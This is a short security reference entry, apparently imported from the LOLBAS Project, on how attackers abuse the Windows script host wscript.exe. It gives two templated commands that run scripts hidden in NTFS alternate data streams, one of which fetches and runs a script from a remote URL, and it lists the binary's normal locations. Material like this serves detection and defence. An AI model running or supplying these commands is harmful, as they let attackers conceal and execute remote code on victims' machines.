---
title: "Wscript.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, ads]
---
# Wscript.exe

Used by Windows to execute scripts

## How attackers use it
- **ADS** (T1564.004): Execute script stored in an alternate data stream
  `wscript //e:vbscript {PATH}:script.vbs`
- **ADS** (T1564.004): Download and execute script stored in an alternate data stream
  `echo GetObject("script:{REMOTEURL:.js}") > {PATH_ABSOLUTE}:hi.js && wscript.exe {PATH_ABSOLUTE}:hi.js`

## Normal locations
- `C:\Windows\System32\wscript.exe`
- `C:\Windows\SysWOW64\wscript.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
